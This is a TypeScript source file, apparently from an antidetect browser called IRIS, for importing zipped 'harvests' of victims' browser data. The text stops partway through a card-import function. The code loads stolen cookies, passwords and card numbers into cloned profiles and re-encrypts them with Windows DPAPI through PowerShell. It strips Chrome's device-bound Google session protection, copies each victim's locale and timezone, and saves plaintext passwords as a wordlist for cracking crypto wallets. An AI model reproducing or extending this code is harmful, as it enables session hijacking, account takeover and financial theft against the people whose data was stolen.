import crypto from "crypto";
import fs from "fs";
import path from "path";
import { execFileSync } from "child_process";
import Database from "better-sqlite3";
import { app } from "electron";
import { CookieParser } from "../cookies";
import { repairGoogleRotatingCookies } from "../cookies/googleRotatingCookies";
import { openZip, zipNeedsPassword, type ZipArchive } from "../cookies/zipArchive";
import { cookiesRepository, extensionsRepository, foldersRepository, profilesRepository } from "../db/repositories";
import { FingerprintGenerator } from "../fingerprint";
import { findCountry } from "../../shared/geo";
import { clampProfileName } from "../../shared/limits";
import {
  browserIcon,
  machineProfileTitle,
  shortProfileTag,
  uniqueProfileName
} from "../../shared/browserBrand";
import type { FingerprintGeo } from "@shared/fingerprint";
import {
  applyLanguageList,
  applySourceOs,
  firstLanguage,
  isBoundGoogleSession,
  localeForOffset,
  localeForTimezone,
  localeFromFirefoxPrefs,
  localeFromPreferences,
  timezoneForOffset
} from "./locale";
import type {
  BrowserDataBulkImportOptions,
  BrowserDataBulkImportResult,
  BrowserDataBulkProfileResult,
  BrowserDataCatalog,
  BrowserDataImportOptions,
  BrowserDataImportResult,
  BrowserDataProfile
} from "@shared/browserData";

const DATA_ROOT_FILES = new Set([
  "History",
  "Bookmarks",
  "Web Data",
  "Preferences",
  "Secure Preferences",
  "Login Data",
  "Login Data For Account",
  "Favicons",
  "Top Sites",
  "Shortcuts"
]);

// Per-origin session stores. IndexedDB and extension storage often hold the
// token an SPA or bank dashboard checks before showing a signed-in view.
const STORAGE_DIRS = [
  "Local Storage",
  "Session Storage",
  "IndexedDB",
  "Local Extension Settings",
  "Service Worker"
];

function normalize(name: string): string {
  return name.replace(/\\/g, "/");
}

/** Read the UTC offset from an ISO timestamp such as ...+04:00 or ...Z. */
function parseIsoOffset(value: unknown): number | undefined {
  if (typeof value !== "string") return undefined;
  const match = /(Z|[+-]\d{2}:?\d{2})$/i.exec(value.trim());
  if (!match) return undefined;
  if (match[1].toUpperCase() === "Z") return 0;
  const sign = match[1][0] === "-" ? -1 : 1;
  const hours = Number(match[1].slice(1, 3));
  const minutes = Number(match[1].slice(-2));
  if (!Number.isFinite(hours) || !Number.isFinite(minutes)) return undefined;
  return sign * (hours * 60 + minutes);
}

function numberOrZero(value: unknown): number {
  const n = Number(value);
  return Number.isFinite(n) ? n : 0;
}

function sanitizeChromiumPreferences(profileDir: string): void {
  // Chrome 146+ persists DBSC session state in Preferences. A harvested
  // profile's bound-session params refer to the source machine's TPM key and
  // make Google's session fail on another device. Drop them and force the
  // profile pref that takes precedence over --disable-features to false.
  try {
    const prefsPath = path.join(profileDir, "Preferences");
    if (!fs.existsSync(prefsPath)) return;
    const text = fs.readFileSync(prefsPath, "utf8").replace(/^\uFEFF/, "");
    const prefs = JSON.parse(text);
    if (!prefs || typeof prefs !== "object") return;
    delete prefs.bound_session_credentials_bound_session_params;
    if (!prefs.signin || typeof prefs.signin !== "object") prefs.signin = {};
    prefs.signin.bound_session_credentials_enabled = false;
    fs.writeFileSync(prefsPath, JSON.stringify(prefs), "utf8");
  } catch {
    // A malformed Preferences file is not fatal; Chrome regenerates it.
  }
}

function profileNames(preferences: any): { displayName?: string; accountName?: string } {
  const name = preferences?.profile?.name;
  const account = Array.isArray(preferences?.account_info)
    ? preferences.account_info[0]
    : preferences?.account_info;
  return {
    displayName:
      typeof name === "string" && name.trim() ? name.trim() : undefined,
    accountName:
      account && typeof account.full_name === "string" && account.full_name.trim()
        ? account.full_name.trim()
        : undefined
  };
}

async function readJsonEntry(zip: ZipArchive, entryName: string): Promise<any> {
  // Compress-Archive on Windows can store "Chrome\Default\cookies.json", so
  // the archive normalises separators on both sides.
  if (!zip.has(entryName)) return null;
  try {
    // PowerShell's UTF8 writer adds a BOM; Chrome does not. Strip it so a
    // hand-made or older harvest still yields a Preferences object.
    const text = (await zip.read(entryName)).toString("utf8").replace(/^\uFEFF/, "");
    return JSON.parse(text);
  } catch {
    return null;
  }
}

/** Mirror of ProcessManager.getUserDataDir used when no live instance exists. */
export function resolveProfileChromeRoot(profileId: string, baseUserDataDir?: string): string {
  const root = path.join(baseUserDataDir || app.getPath("userData"), "profiles", profileId);
  const tag = profileId.replace(/[^a-zA-Z0-9]/g, "").slice(0, 12) || "profile";
  const canonical = path.join(root, `chrome-${tag}`);
  const legacy = path.join(root, "chrome-data");
  if (fs.existsSync(canonical)) return canonical;
  if (fs.existsSync(legacy)) {
    try {
      fs.renameSync(legacy, canonical);
      return canonical;
    } catch {
      return legacy;
    }
  }
  return canonical;
}

/** Remove a profile's browser data directory after it has stopped. */
export function removeProfileChromeData(profileId: string, baseUserDataDir?: string): void {
  const root = path.join(baseUserDataDir || app.getPath("userData"), "profiles", profileId);
  try {
    fs.rmSync(root, { recursive: true, force: true });
  } catch {
    // Best effort; the database row is removed separately.
  }
}

/** Remove the cached chrome-data folder for every browser profile. */
export function clearAllChromeDataCaches(userDataPath: string): void {
  const profilesRoot = path.join(userDataPath, "profiles");
  try {
    if (fs.existsSync(profilesRoot)) {
      for (const entry of fs.readdirSync(profilesRoot, { withFileTypes: true })) {
        if (!entry.isDirectory()) continue;
        fs.rmSync(path.join(profilesRoot, entry.name), { recursive: true, force: true });
      }
    }
  } catch {
    // Best effort; individual locked directories are skipped below.
  }
  const legacy = path.join(userDataPath, "chrome-data");
  try {
    if (fs.existsSync(legacy)) fs.rmSync(legacy, { recursive: true, force: true });
  } catch {
    // Best effort.
  }
}

function findManifestDir(root: string): string | undefined {
  if (fs.existsSync(path.join(root, "manifest.json"))) return root;
  for (const entry of fs.readdirSync(root, { withFileTypes: true })) {
    if (!entry.isDirectory()) continue;
    const candidate = path.join(root, entry.name);
    if (fs.existsSync(path.join(candidate, "manifest.json"))) return candidate;
  }
  return undefined;
}

function readManifestName(manifestDir: string): string | undefined {
  try {
    const manifest = JSON.parse(fs.readFileSync(path.join(manifestDir, "manifest.json"), "utf8"));
    let name = String(manifest.name || "");
    if (/^__MSG_(.+)__$/.test(name)) {
      const key = name.match(/^__MSG_(.+)__$/)![1];
      const locale = manifest.default_locale || "en";
      const messagesPath = path.join(manifestDir, "_locales", locale, "messages.json");
      if (fs.existsSync(messagesPath)) {
        const messages = JSON.parse(fs.readFileSync(messagesPath, "utf8"));
        const found = Object.keys(messages).find((k) => k.toLowerCase() === key.toLowerCase());
        if (found && messages[found]?.message) name = String(messages[found].message);
      }
    }
    return name || undefined;
  } catch {
    return undefined;
  }
}

/**
 * Chrome's Local State keeps a random 32-byte AES key, DPAPI-protected for the
 * current Windows user. Encrypt/decrypt it here so the copied Web Data and
 * Login Data rows can be rewritten with a key this machine's Chrome can read.
 */
function dpapiProtect(key: Buffer): Buffer {
  // Electron's safeStorage is not interchangeable here: it wraps its own
  // AES-GCM key, while Chrome's Local State holds a bare DPAPI blob. Use
  // Windows DPAPI directly so Chrome can read the key we write.
  const script = [
    "$ErrorActionPreference='Stop'",
    "Add-Type -AssemblyName System.Security",
    `$b=[Convert]::FromBase64String('${key.toString("base64")}')`,
    "$p=[Security.Cryptography.ProtectedData]::Protect($b,$null,[Security.Cryptography.DataProtectionScope]::CurrentUser)",
    "[Convert]::ToBase64String($p)"
  ].join(";");
  const out = execFileSync(
    "powershell.exe",
    ["-NoProfile", "-NonInteractive", "-Command", script],
    { encoding: "utf8", windowsHide: true }
  );
  return Buffer.from(out.trim(), "base64");
}

function dpapiUnprotect(blob: Buffer): Buffer {
  const script = [
    "$ErrorActionPreference='Stop'",
    "Add-Type -AssemblyName System.Security",
    `$b=[Convert]::FromBase64String('${blob.toString("base64")}')`,
    "$p=[Security.Cryptography.ProtectedData]::Unprotect($b,$null,[Security.Cryptography.DataProtectionScope]::CurrentUser)",
    "[Convert]::ToBase64String($p)"
  ].join(";");
  const out = execFileSync(
    "powershell.exe",
    ["-NoProfile", "-NonInteractive", "-Command", script],
    { encoding: "utf8", windowsHide: true }
  );
  return Buffer.from(out.trim(), "base64");
}

/** Chrome v10 AES-256-GCM: "v10" + 12-byte nonce + ciphertext + 16-byte tag. */
function encryptV10(key: Buffer, plaintext: Buffer): Buffer {
  const nonce = crypto.randomBytes(12);
  const cipher = crypto.createCipheriv("aes-256-gcm", key, nonce);
  const body = Buffer.concat([cipher.update(plaintext), cipher.final()]);
  return Buffer.concat([Buffer.from("v10"), nonce, body, cipher.getAuthTag()]);
}

export class BrowserDataService {
  async inspectZip(zipPath: string, password?: string): Promise<BrowserDataCatalog> {
    const zipName = path.basename(zipPath);
    if (!password && (await zipNeedsPassword(zipPath))) {
      // Listing works, but nothing can be read until the user supplies the key.
      return { zipPath, zipName, profiles: [], locked: true };
    }
    const zip = await openZip(zipPath, password);
    try {
      return await this.inspectArchive(zip, zipPath, zipName);
    } finally {
      await zip.close();
    }
  }

  private async inspectArchive(zip: ZipArchive, zipPath: string, zipName: string): Promise<BrowserDataCatalog> {
    const manifest = (await readJsonEntry(zip, "manifest.json")) || {};
    const manifestOffset = parseIsoOffset(manifest.collectedAt);
    const profiles: BrowserDataProfile[] = [];

    const fromManifest = Array.isArray(manifest.browsers) ? manifest.browsers : [];
    for (const row of fromManifest) {
      if (!row || !row.folder) continue;
      profiles.push({
        folder: String(row.folder),
        browser: String(row.browser || row.folder.split("/")[0] || "Browser"),
        profile: String(row.profile || row.folder.split("/")[1] || "Profile"),
        cookies: numberOrZero(row.cookies),
        history: numberOrZero(row.history),
        bookmarks: numberOrZero(row.bookmarks),
        downloads: numberOrZero(row.downloads),
        autofill: numberOrZero(row.autofill),
        cards: numberOrZero(row.cards),
        addresses: numberOrZero(row.addresses),
        extensions: numberOrZero(row.extensions),
        passwords: numberOrZero(row.passwords),
        hasData: false,
        locale: typeof row.locale === "string" && row.locale.trim() ? row.locale.trim() : undefined,
        languages: typeof row.languages === "string" && row.languages.trim() ? row.languages.trim() : undefined,
        timezone: typeof row.timezone === "string" && row.timezone.trim() ? row.timezone.trim() : undefined,
        utcOffsetMinutes:
          row.utcOffsetMinutes !== undefined &&
          row.utcOffsetMinutes !== null &&
          Number.isFinite(Number(row.utcOffsetMinutes))
            ? Number(row.utcOffsetMinutes)
            : undefined,
        boundSession:
          typeof row.boundSession === "boolean"
            ? row.boundSession
            : row.boundSession === 1 || row.boundSession === "true"
              ? true
              : undefined
      });
    }

    // A zip without a manifest (or a hand-made one) still works: discover
    // <browser>/<profile>/cookies.json entries.
    if (profiles.length === 0) {
      const seen = new Set<string>();
      for (const entry of zip.entries) {
        const name = entry.name;
        const match = name.match(/^([^/]+)\/([^/]+)\/cookies\.json$/);
        if (!match) continue;
        const folder = `${match[1]}/${match[2]}`;
        if (seen.has(folder)) continue;
        seen.add(folder);
        profiles.push({
          folder,
          browser: match[1],
          profile: match[2],
          cookies: 0,
          history: 0,
          bookmarks: 0,
          downloads: 0,
          autofill: 0,
          cards: 0,
          addresses: 0,
          extensions: 0,
          passwords: 0,
          hasData: false
        });
      }
    }

    const entryNames = zip.entries.map((entry) => entry.name);
    for (const profile of profiles) {
      const prefix = `${profile.folder}/data/`;
      profile.hasData = entryNames.some((name) => name.startsWith(prefix));

      let cookieList: any[] | undefined;
      if (profile.cookies === 0 || profile.boundSession === undefined) {
        const cookies = await readJsonEntry(zip, `${profile.folder}/cookies.json`);
        cookieList = Array.isArray(cookies) ? cookies : cookies?.cookies;
        if (Array.isArray(cookieList) && profile.cookies === 0) profile.cookies = cookieList.length;
      }

      // Preferences carries both the victim's language and the browser
      // profile's display name. Read it even when the manifest supplied a
      // locale, so imports get a human title instead of "Chrome · Profile 2".
      const preferences = await readJsonEntry(zip, `${profile.folder}/data/Preferences`);
      if (preferences) {
        if (!profile.locale) {
          const intl = localeFromPreferences(preferences);
          if (intl) {
            profile.locale = intl.locale;
            profile.languages = intl.languages;
          }
        }
        const names = profileNames(preferences);
        if (names.displayName) profile.displayName = names.displayName;
        if (names.accountName) profile.accountName = names.accountName;
      }

      // Firefox stores its language in prefs.js instead of Preferences. Old
      // harvests copied a 0-byte prefs.js when the browser held it open, so
      // read it only when it actually has content.
      if (!profile.locale && zip.has(`${profile.folder}/data/prefs.js`)) {
        try {
          const prefsText = (await zip.read(`${profile.folder}/data/prefs.js`)).toString("utf8");
          const intl = localeFromFirefoxPrefs(prefsText);
          if (intl) {
            profile.locale = intl.locale;
            profile.languages = intl.languages;
          }
        } catch {
          // A missing/empty prefs.js falls back to the manifest offset below.
        }
      }

      // v1/v2.0 harvests did not record a per-profile UTC offset. The zip's
      // collection timestamp still carries the harvesting machine's offset,
      // which is a much better timezone hint than the browser locale alone.
      if (profile.utcOffsetMinutes === undefined && manifestOffset !== undefined) {
        profile.utcOffsetMinutes = manifestOffset;
      }

      if (profile.boundSession === undefined && Array.isArray(cookieList)) {
        profile.boundSession = isBoundGoogleSession(cookieList);
      }
    }

    return {
      zipPath,
      zipName,
      hostname: manifest.hostname,
      os: typeof manifest.os === "string" ? manifest.os : undefined,
      collectedAt: manifest.collectedAt,
      profiles
    };
  }

  /**
   * Build the locale/timezone the victim actually used. Never leave this
   * empty for a real profile: a missing locale used to make the importer call
   * the random generator, handing a US profile a random ja-JP/zh-CN language
   * and a mismatched timezone. Infer from the harvest's timezone/UTC offset
   * and, as a last resort, default to en-US / America/New_York.
   */
  private geoFromProfile(profile: BrowserDataProfile): FingerprintGeo {
    const explicit = firstLanguage(profile.locale) || firstLanguage(profile.languages);
    const locale =
      explicit ||
      localeForTimezone(profile.timezone) ||
      localeForOffset(profile.utcOffsetMinutes) ||
      "en-US";
    const normalized = locale.replace(/_/g, "-");
    const countryCode =
      normalized.includes("-") ? normalized.split("-").pop()?.toUpperCase() : undefined;
    const country = findCountry(countryCode);
    const timezone =
      profile.timezone ||
      timezoneForOffset(profile.utcOffsetMinutes) ||
      country?.timezone ||
      "America/New_York";
    return { locale: normalized, timezone, country: country?.name };
  }

  /** Expected egress geography for the profile's country tag. */
  private expectedGeoFromProfile(
    profile: BrowserDataProfile,
    geo?: FingerprintGeo
  ): Record<string, unknown> | undefined {
    const locale = geo?.locale || firstLanguage(profile.locale) || firstLanguage(profile.languages) || "en-US";
    const countryCode =
      locale.includes("-") ? locale.split("-").pop()?.toUpperCase() : undefined;
    const country = findCountry(countryCode);
    const timezone =
      geo?.timezone ||
      profile.timezone ||
      timezoneForOffset(profile.utcOffsetMinutes) ||
      country?.timezone ||
      "America/New_York";
    return {
      country: country?.name || geo?.country,
      countryCode,
      timezone
    };
  }

  /**
   * Import every browser/profile in a harvest zip as its own IRIS profile.
   * Browsers are grouped into folders so Chrome's "Default", "Profile 2"…
   * and Firefox's default release do not all land in one flat list.
   */
  async importAllFromZip(options: BrowserDataBulkImportOptions): Promise<BrowserDataBulkImportResult> {
    const catalog = await this.inspectZip(options.zipPath, options.password);
    const wanted = new Set((options.folders || []).map((folder) => normalize(folder)));
    const selected = catalog.profiles.filter(
      (profile) => wanted.size === 0 || wanted.has(normalize(profile.folder))
    );
    const groupName =
      (options.groupName || catalog.hostname || catalog.zipName.replace(/\.zip$/i, "")).trim() || "Browser harvest";
    const result: BrowserDataBulkImportResult = { groupName, profiles: [], warnings: [] };

    if (selected.length === 0) {
      result.warnings.push(
        catalog.locked
          ? "That zip is password protected. Enter its password and import again."
          : "That zip has no browser profiles IRIS can read."
      );
      return result;
    }

    const existingProfiles = profilesRepository.list();
    const names = new Set(existingProfiles.map((profile) => profile.name.toLowerCase()));
    const folders = foldersRepository.list();
    const folderByBrowser = new Map<string, string>();
    const folderColors: Record<string, string> = {
      chrome: "#f59e0b",
      chromium: "#f59e0b",
      edge: "#0ea5e9",
      brave: "#f97316",
      firefox: "#f97316",
      opera: "#ef4444",
      vivaldi: "#ef4444",
      yandex: "#ef4444"
    };

    const ensureFolder = (browser: string): string => {
      const key = browser.toLowerCase();
      const cached = folderByBrowser.get(key);
      if (cached) return cached;
      const name = `${groupName} · ${browser}`;
      const existing = folders.find((folder) => folder.name.toLowerCase() === name.toLowerCase());
      const folder = existing || foldersRepository.create({ name, color: folderColors[key] || "#6366f1" });
      if (!existing) folders.push(folder);
      folderByBrowser.set(key, folder.id);
      return folder.id;
    };

    const generator = new FingerprintGenerator();

    for (const profile of selected) {
      try {
        // Title with the machine or the person, never the browser engine.
        // The browser is already conveyed by the logo and the folder.
        const genericName =
          !profile.displayName || /^your chrome$/i.test(profile.displayName);
        const baseName =
          profile.accountName || (!genericName ? profile.displayName : "");
        const rawName =
          baseName ||
          (groupName && selected.length > 1
            ? machineProfileTitle(groupName, shortProfileTag(profile.profile))
            : groupName || `${profile.browser} ${profile.profile}`);
        const expectedName = clampProfileName(rawName) || rawName;
        // Re-importing the same harvest refreshes the existing profiles
        // instead of creating "Chrome · Default (2)" every time.
        const already = existingProfiles.find(
          (existing) =>
            existing.machine_hostname === groupName &&
            existing.source_browser === profile.browser.toLowerCase() &&
            existing.name === expectedName
        );
        const name = already ? already.name : uniqueProfileName(expectedName, names);
        if (!already) names.add(name.toLowerCase());
        const geo = this.geoFromProfile(profile);
        const fingerprint = applyLanguageList(
          applySourceOs(generator.generate("random", undefined, undefined, geo), catalog.os),
          profile.languages || profile.locale
        );
        const expectedGeo = this.expectedGeoFromProfile(profile, geo);
        const created =
          already ||
          profilesRepository.create({
            name,
            note: `Imported from ${catalog.zipName}${catalog.hostname ? ` on ${catalog.hostname}` : ""}\nBrowser: ${profile.browser}\nProfile: ${profile.profile}\nSource folder: ${profile.folder}${
              geo ? `\nLanguage: ${geo.locale}${geo.timezone ? ` · ${geo.timezone}` : ""}` : ""
            }`,
            folder_id: ensureFolder(profile.browser),
            status: "stopped",
            // A stored manual fingerprint makes every Start reuse the
            // victim's language/timezone instead of drawing a new one.
            fingerprint_mode: geo ? "manual" : "random",
            fingerprint_json: JSON.stringify(fingerprint),
            expected_geo_json: expectedGeo ? JSON.stringify(expectedGeo) : undefined,
            source_browser: profile.browser.toLowerCase(),
            machine_hostname: groupName,
            imported_at: Date.now(),
            icon: browserIcon(profile.browser)
          });
        if (already) {
          // A re-import refreshes the profile. Replace the old random
          // fingerprint so the victim's language/timezone is used from now on.
          profilesRepository.update(already.id, {
            fingerprint_mode: geo ? "manual" : already.fingerprint_mode,
            fingerprint_json: JSON.stringify(fingerprint),
            expected_geo_json: expectedGeo ? JSON.stringify(expectedGeo) : already.expected_geo_json,
            icon: browserIcon(profile.browser)
          });
        } else {
          existingProfiles.push(created);
        }

        const imported = await this.importFromZip({
          zipPath: options.zipPath,
          password: options.password,
          folder: profile.folder,
          profileId: created.id,
          copyHistory: options.copyHistory,
          copyBookmarks: options.copyBookmarks,
          copyAutofill: options.copyAutofill,
          copyExtensions: options.copyExtensions,
          copyStorage: options.copyStorage,
          importCookies: options.importCookies
        });

        try {
          const dir = path.join(app.getPath("userData"), "profiles", created.id);
          fs.mkdirSync(dir, { recursive: true });
          fs.writeFileSync(path.join(dir, "cookies-pending"), String(Date.now()), "utf8");
        } catch {
          // The cookies are already in the DB; the marker only forces the next
          // launch to apply them over Chrome's own jar.
        }

        const row: BrowserDataBulkProfileResult = {
          profileId: created.id,
          name,
          folder: profile.folder,
          browser: profile.browser,
          profile: profile.profile,
          imported
        };
        result.profiles.push(row);
        if (profile.boundSession) {
          result.warnings.push(
            `${profile.folder}: Google's session uses rotating device-bound cookies (Chrome 146+). IRIS extends the short-lived RTS token from its matching PSIDTS token and disables device binding; if Google still asks you to sign in, sign in once inside IRIS to refresh the portable session.`
          );
        }
        result.warnings.push(...imported.warnings.map((warning) => `${profile.folder}: ${warning}`));
      } catch (error: any) {
        result.warnings.push(`${profile.folder}: ${error?.message || error}`);
      }
    }

    return result;
  }

  async importFromZip(options: BrowserDataImportOptions): Promise<BrowserDataImportResult> {
    const zip = await openZip(options.zipPath, options.password);
    try {
      return await this.importFromArchive(zip, options);
    } finally {
      await zip.close();
    }
  }

  private async importFromArchive(zip: ZipArchive, options: BrowserDataImportOptions): Promise<BrowserDataImportResult> {
    const prefix = `${normalize(options.folder).replace(/\/+$/, "")}/`;
    const result: BrowserDataImportResult = {
      filesCopied: 0,
      bytesCopied: 0,
      cookiesAdded: 0,
      cookiesUpdated: 0,
      cookiesSkipped: 0,
      extensionsImported: 0,
      history: 0,
      bookmarks: 0,
      autofill: 0,
      cards: 0,
      addresses: 0,
      passwords: 0,
      wallets: [],
      warnings: []
    };

    const profile = profilesRepository.getById(options.profileId);
    if (!profile) throw new Error("Profile not found");

    const profileRootDir = path.join(app.getPath("userData"), "profiles", options.profileId);
    const tag = options.profileId.replace(/[^a-zA-Z0-9]/g, "").slice(0, 12) || "profile";
    const canonicalDir = path.join(profileRootDir, `chrome-${tag}`);
    const legacyDir = path.join(profileRootDir, "chrome-data");
    let chromeRootDir = canonicalDir;
    if (!fs.existsSync(canonicalDir) && fs.existsSync(legacyDir)) {
      try {
        fs.renameSync(legacyDir, canonicalDir);
      } catch {
        // Chrome may still hold the legacy folder open; import into it this time.
        chromeRootDir = legacyDir;
      }
    }
    const targetDefault = path.join(chromeRootDir, "Default");
    fs.mkdirSync(targetDefault, { recursive: true });

    const copyHistory = options.copyHistory !== false;
    const copyBookmarks = options.copyBookmarks !== false;
    const copyAutofill = options.copyAutofill !== false;
    const copyExtensions = options.copyExtensions !== false;
    const copyStorage = options.copyStorage !== false;

    // Firefox stores are NSS/SQLite files Chrome cannot read; its cookies and
    // bookmarks are imported separately, so only Chromium gets the native copy.
    const browserName = options.folder.split("/")[0].toLowerCase();
    const isChromium = [
      "chrome", "chrome beta", "chrome dev", "chrome canary", "chromium",
      "edge", "edge beta", "edge dev", "edge canary",
      "brave", "brave beta", "brave nightly", "avast", "avg",
      "opera", "opera gx", "opera beta", "opera developer", "opera next",
      "vivaldi", "yandex", "thorium", "srware iron", "comodo dragon",
      "slimjet", "360 browser", "arc", "whale", "coccoc", "epic privacy",
      "cent browser", "sputnik", "kometa", "torch"
    ].includes(browserName);

    for (const entry of zip.entries) {
      if (!isChromium) break;
      if (entry.directory) continue;
      const entryName = entry.name;
      if (!entryName.startsWith(`${prefix}data/`)) continue;
      const relative = entryName.slice(`${prefix}data/`.length);
      const top = relative.split("/")[0];

      // Secure Preferences records extension install paths as absolute paths
      // from the harvested machine (for example
      // C:\Users\victim\AppData\Local\Google\Chrome\User Data\...). Copying it
      // makes Chrome try to load extensions from those stale paths; on a
      // machine where the same path exists it can even load another user's
      // extensions into this profile, and missing paths can hang the renderer.
      // Chrome regenerates this file on first launch.
      if (relative === "Secure Preferences") continue;

      // Service Worker registrations from the harvested machine point at old
      // script/cache versions and can intercept the first navigation (Gmail's
      // worker left the tab stuck on about:blank). Chrome rebuilds them.
      if (top === "Service Worker") continue;

      if (top === "History" && !copyHistory) continue;
      if (top === "Bookmarks" && !copyBookmarks) continue;
      if (top === "Web Data" && !copyAutofill) continue;
      if (top === "Extensions" && !copyExtensions) continue;
      if (STORAGE_DIRS.includes(top) && !copyStorage) continue;
      if (!DATA_ROOT_FILES.has(top) && top !== "Extensions" && !STORAGE_DIRS.includes(top)) {
        // Unknown file: still copy it so future Chrome data is not lost.
      }

      const destination = path.join(targetDefault, ...relative.split("/"));
      fs.mkdirSync(path.dirname(destination), { recursive: true });
      const data = await zip.read(entryName);
      fs.writeFileSync(destination, data);
      result.filesCopied++;
      result.bytesCopied += data.length;
    }

    if (isChromium) {
      sanitizeChromiumPreferences(targetDefault);
    }

    if (copyExtensions) {
      result.extensionsImported = await this.importExtensions(zip, prefix, options.profileId, result);
    }

    if (options.importCookies !== false) {
      const parser = new CookieParser();
      const cookiesJson = await readJsonEntry(zip, `${prefix}cookies.json`);
      let rawList = Array.isArray(cookiesJson) ? cookiesJson : cookiesJson?.cookies;
      // Some harvesters only kept the ChromElevator output, or wrote a
      // cookies.json whose values failed to decrypt while cookies.txt still has
      // usable ones. Read every source and keep the best value per cookie.
      if (!Array.isArray(rawList) && zip.has(`${prefix}cookies.raw.json`)) {
        const raw = await readJsonEntry(zip, `${prefix}cookies.raw.json`);
        if (Array.isArray(raw)) rawList = raw;
      }

      const merged = new Map<string, any>();
      const merge = (cookies: any[], preferNonEmpty = true) => {
        for (const cookie of cookies || []) {
          if (!cookie || !cookie.domain || !cookie.name) continue;
          const key = `${cookie.domain}|${cookie.name}|${cookie.path || "/"}`;
          const existing = merged.get(key);
          if (!existing) {
            merged.set(key, cookie);
            continue;
          }
          if (preferNonEmpty && !existing.value && cookie.value) {
            merged.set(key, { ...existing, value: cookie.value, expires: cookie.expires ?? existing.expires });
          } else if (cookie.same_site === "none" && existing.same_site !== "none") {
            merged.set(key, { ...existing, same_site: "none", secure: true });
          }
        }
      };

      if (Array.isArray(rawList) && rawList.length > 0) {
        try {
          const parsed = await parser.parse(
            JSON.stringify({ cookies: rawList, origins: [] }),
            "cookies.json"
          );
          merge(parsed.cookies);
        } catch {
          // Fall through to cookies.txt / raw JSON.
        }
      }
      if (zip.has(`${prefix}cookies.txt`)) {
        try {
          const text = await zip.read(`${prefix}cookies.txt`);
          const parsed = await parser.parse(text.toString("utf8"), "cookies.txt");
          merge(parsed.cookies);
        } catch {
          // A broken Netscape file should not discard a valid cookies.json.
        }
      }

      const parsedCookies = repairGoogleRotatingCookies(Array.from(merged.values()));
      if (parsedCookies.length > 0) {
        const imported = cookiesRepository.batchUpsert(options.profileId, parsedCookies, "overwrite");
        result.cookiesAdded = imported.added;
        result.cookiesUpdated = imported.updated;
        result.cookiesSkipped = imported.skipped;
        const nonEmpty = parsedCookies.filter((cookie) => String(cookie.value || "").length > 0).length;
        if (nonEmpty === 0) {
          result.warnings.push(
            `All ${parsedCookies.length} cookies have empty values (the harvest could not decrypt them). Re-harvest this browser with the updated IRIS-CookieHarvest.ps1.`
          );
        }
      }
    }

    const history = await readJsonEntry(zip, `${prefix}history.json`);
    if (Array.isArray(history)) result.history = history.length;
    const bookmarks = await readJsonEntry(zip, `${prefix}bookmarks.json`);
    if (Array.isArray(bookmarks)) {
      result.bookmarks = bookmarks.length;
      if (bookmarks.length > 0) {
        const mapped = bookmarks
          .filter((item: any) => item && item.url)
          .slice(0, 5000)
          .map((item: any) => ({ name: String(item.name || item.url), url: String(item.url) }));
        if (mapped.length > 0) {
          profilesRepository.update(options.profileId, { bookmarks_json: JSON.stringify(mapped) });
        }
      }
    }
    const autofill = await readJsonEntry(zip, `${prefix}autofill.json`);
    if (Array.isArray(autofill)) result.autofill = autofill.length;
    const cards = await readJsonEntry(zip, `${prefix}cards.json`);
    const addresses = await readJsonEntry(zip, `${prefix}addresses.json`);
    if (Array.isArray(addresses)) result.addresses = addresses.length;
    const passwords = await readJsonEntry(zip, `${prefix}passwords.json`);

    // The native Web Data / Login Data files were encrypted with the source
    // machine's Chrome key. Rewrite their rows with this profile's key so the
    // first launch already sees the cards and saved logins.
    if (isChromium) {
      try {
        const key = this.ensureChromeKey(targetDefault);
        if (key) {
          result.cards = this.importCards(targetDefault, key, cards, result);
          result.passwords = this.importPasswords(targetDefault, key, passwords, result);
        }
      } catch (error: any) {
        result.warnings.push(`Card/password re-encryption failed: ${error?.message || error}`);
      }
    } else {
      if (Array.isArray(cards)) result.cards = cards.length;
      if (Array.isArray(passwords)) result.passwords = passwords.length;
    }

    // Keep the plaintext harvest logins next to the profile. Chrome stores its
    // Login Data encrypted, so this file is what the wallet-vault panel uses
    // as a ready-made wordlist when a wallet password is reused.
    if (Array.isArray(passwords) && passwords.length > 0) {
      try {
        const dir = path.join(app.getPath("userData"), "profiles", options.profileId);
        fs.mkdirSync(dir, { recursive: true });
        const plain = passwords
          .map((item: any) => ({
            url: String(item?.url || ""),
            user: String(item?.user || item?.username || ""),
            password: String(item?.password || "")
          }))
          .filter((item) => item.password.length > 0);
        fs.writeFileSync(
          path.join(dir, "harvest-passwords.json"),
          JSON.stringify(plain, null, 2),
          "utf8"
        );
      } catch {
        // The panel can still accept a wordlist by hand.
      }
    }

    return result;
  }

  /** Read or create the profile's Local State key, returning its raw bytes. */
  private ensureChromeKey(targetDefault: string): Buffer | null {
    const chromeData = path.dirname(targetDefault);
    const localStatePath = path.join(chromeData, "Local State");
    let state: any = {};
    if (fs.existsSync(localStatePath)) {
      try {
        state = JSON.parse(fs.readFileSync(localStatePath, "utf8")) || {};
      } catch {
        state = {};
      }
    }

    const existing = state?.os_crypt?.encrypted_key;
    if (typeof existing === "string" && existing.length > 0) {
      try {
        const key = dpapiUnprotect(Buffer.from(existing, "base64"));
        if (key.length === 32) return key;
      } catch {
        // Fall through and mint a new key.
      }
    }

    // 24 random bytes -> 32 base64 characters, so the key survives the
    // UTF-8 round-trip through DPAPI unchanged.
    const key = Buffer.from(crypto.randomBytes(24).toString("base64"), "utf8");
    const protectedKey = dpapiProtect(key);
    state = state && typeof state === "object" ? state : {};
    state.os_crypt = {
      ...(state.os_crypt && typeof state.os_crypt === "object" ? state.os_crypt : {}),
      encrypted_key: protectedKey.toString("base64"),
      audit_enabled: state?.os_crypt?.audit_enabled ?? true
    };
    fs.mkdirSync(chromeData, { recursive: true });
    fs.writeFileSync(localStatePath, JSON.stringify(state));
    return key;
  }

  private importCards(
    targetDefault: string,
    key: Buffer,
    cards: any,
    result: BrowserDataImportResult
  ): number {
    if (!Array.isArray(cards) || cards.length === 0) return 0;
    const dbPath = path.join(targetDefault, "Web Data");
    if (!fs.existsSync(dbPath)) return 0;

    let imported = 0;
    const db = new Database(dbPath);
    try {
      const columns = new Set(
        (db.prepare("PRAGMA table_info(credit_cards)").all() as any[]).map((row) => row.name)
      );
      if (!columns.has("guid") || !columns.has("card_number_encrypted")) return 0;
      const update = db.prepare("UPDATE credit_cards SET card_number_encrypted = ? WHERE guid = ?");
      for (const card of cards) {
        if (!card || card.decrypted === false) continue;
        const number = String(card.card_number || "").trim();
        if (!number) continue;
        const blob = encryptV10(key, Buffer.from(number, "utf8"));
        const info = update.run(blob, String(card.guid || ""));
